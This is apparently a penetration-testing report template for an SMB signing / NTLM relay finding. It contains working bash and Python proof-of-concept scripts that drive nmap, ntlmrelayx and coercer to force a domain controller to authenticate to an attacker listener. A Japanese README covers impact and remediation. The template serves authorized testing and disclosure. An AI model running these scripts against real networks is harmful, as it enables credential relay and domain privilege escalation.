---
type: smb_signing
---

# SMB Signing / NTLM Relay PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
# Vulnerability: SMB signing not required on {RELAY_TARGET} → NTLM relay
set -euo pipefail

RELAY_TARGET="{RELAY_TARGET}"        # e.g. 10.0.0.10
COERCION_TARGET="{COERCION_TARGET}"  # DC that will authenticate to listener
LOW_PRIV_USER="{LOW_PRIV_USER}"
LOW_PRIV_PASSWORD="{LOW_PRIV_PASSWORD_REDACTED}"
DOMAIN="{DOMAIN}"
ATTACKER_LISTENER_IP="{ATTACKER_LISTENER_IP}"

echo "=== Step 1: Verify SMB signing is not required ==="
nmap --script smb2-security-mode -p 445 "${RELAY_TARGET}"

echo "=== Step 2: Start NTLM relay listener (background) ==="
echo "${RELAY_TARGET}" > /tmp/relay_targets.txt
ntlmrelayx.py -tf /tmp/relay_targets.txt -smb2support --no-smb-server &
RELAY_PID=$!
sleep 2

echo "=== Step 3: Coerce ${COERCION_TARGET} to authenticate to listener ==="
coercer coerce -u "${LOW_PRIV_USER}" -p "${LOW_PRIV_PASSWORD}" \
  -d "${DOMAIN}" -l "${ATTACKER_LISTENER_IP}" -t "${COERCION_TARGET}"

echo "=== Step 4: Wait for relay to complete ==="
sleep 10
kill "${RELAY_PID}" 2>/dev/null || true

echo "=== Verification ==="
echo "Check ntlmrelayx output above for 'Authenticating against' and successful action."
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

NTLM relay against {RELAY_TARGET} (SMB signing not required).
Drives ntlmrelayx + coercer subprocesses and inspects their output.
"""
import subprocess
import sys
import time
from pathlib import Path

RELAY_TARGET = "{RELAY_TARGET}"
COERCION_TARGET = "{COERCION_TARGET}"
LOW_PRIV_USER = "{LOW_PRIV_USER}"
LOW_PRIV_PASSWORD = "{LOW_PRIV_PASSWORD_REDACTED}"
DOMAIN = "{DOMAIN}"
ATTACKER_LISTENER_IP = "{ATTACKER_LISTENER_IP}"


def main():
    targets = Path("/tmp/relay_targets.txt")
    targets.write_text(RELAY_TARGET + "\n")

    relay = subprocess.Popen(
        ["ntlmrelayx.py", "-tf", str(targets), "-smb2support", "--no-smb-server"],
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
    )
    time.sleep(2)

    subprocess.run(
        [
            "coercer", "coerce",
            "-u", LOW_PRIV_USER, "-p", LOW_PRIV_PASSWORD,
            "-d", DOMAIN, "-l", ATTACKER_LISTENER_IP, "-t", COERCION_TARGET,
        ],
        check=False,
    )
    time.sleep(10)
    relay.terminate()
    out, _ = relay.communicate(timeout=5)
    if "Authenticating against" in out and "Target system bootstrapped" in out:
        print("[VULNERABLE] relay succeeded")
        return 0
    print("[INCONCLUSIVE] check ntlmrelayx output for diagnostics")
    print(out)
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## burp.xml

NTLM relay は Burp の対象外 (TCP 445)。Wireshark の `.pcap` を `evidence/relay.pcap`
として添付する。

## README.md

```markdown
# {TITLE}

## Summary
SMB signing が `not_required` (or `disabled`) のため、Cross-protocol NTLM Relay
攻撃により低特権ユーザの資格情報で {RELAY_TARGET} の任意 SMB アクションが
実行可能。

## Severity
HIGH (relay 先で SeImpersonate / SeBackup を持つアカウントへ relay 成功すると
Local System 権限獲得)

## Affected
- Target: {RELAY_TARGET}
- Coercion source: {COERCION_TARGET}

## Reproduction
1. `bash poc.sh` を実行 (要 nmap / impacket / coercer)
2. ntlmrelayx の出力で `[*] Authenticating against {RELAY_TARGET}` を確認
3. relay 成功時は SMB 共有一覧 / セカンダリリ・ロガオン (-c whoami 等) が表示

## Evidence
- `evidence/smb_signing_check.json` — nmap 出力
- `evidence/relay.pcap` — Wireshark 取得 (SMB2 NEGOTIATE → SESSION_SETUP)
- `evidence/ntlmrelayx.log` — リレーセッションログ

## Impact
- 低特権ドメインユーザによる任意ユーザ権限の SMB アクション
- ADCS Web Enrollment が併存する場合、ESC8 経由で Domain Admin 取得経路
- 機密ファイル列挙 / アップロード (RoE 内で確認)

## Remediation
1. **GPO で SMB signing を強制**
   - Computer Configuration → Windows Settings → Security Settings →
     Local Policies → Security Options:
     - "Microsoft network server: Digitally sign communications (always)" = Enabled
2. **MS-EFSRPC (PetitPotam) を緩和**: KB5005413 + Extended Protection for Authentication
3. **LDAP signing と Channel Binding** を併せて強制 (関連経路の遮断)
4. ADCS Web Enrollment を不要なら無効化、もしくは EPA 強制

## References
- ATT&CK: T1557.001 (LLMNR/NBT-NS Poisoning and SMB Relay)
- MS-SMB2 §3.3.5.4
- coercer / impacket / ntlmrelayx の各 README
```
